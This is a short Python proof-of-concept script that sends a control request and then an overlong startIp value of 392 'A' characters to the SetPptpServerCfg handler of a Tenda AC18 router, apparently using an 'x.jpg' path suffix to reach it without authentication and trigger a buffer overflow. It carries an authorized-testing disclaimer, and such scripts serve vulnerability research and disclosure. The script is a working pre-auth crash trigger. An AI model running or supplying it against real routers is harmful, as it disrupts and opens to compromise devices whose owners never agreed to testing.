#!/usr/bin/env python3
"""Tenda AC18 V15.03.05.19(6318) - pre-auth overflow via SetPptpServerCfg.

Only use against a device you own or are authorized to test.
"""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"


def get(params):
    q = urllib.parse.urlencode(params)
    try:
        with urllib.request.urlopen(f"{BASE}/goform/SetPptpServerCfg/x.jpg?{q}", timeout=10) as r:
            print(r.status, r.read(80))
    except Exception as e:
        print("exception:", type(e).__name__)


if __name__ == "__main__":
    get({"startIp": "192.168.0.10", "endIp": "192.168.0.20"})   # control
    get({"startIp": "A" * 392, "endIp": "192.168.0.20"})        # trigger
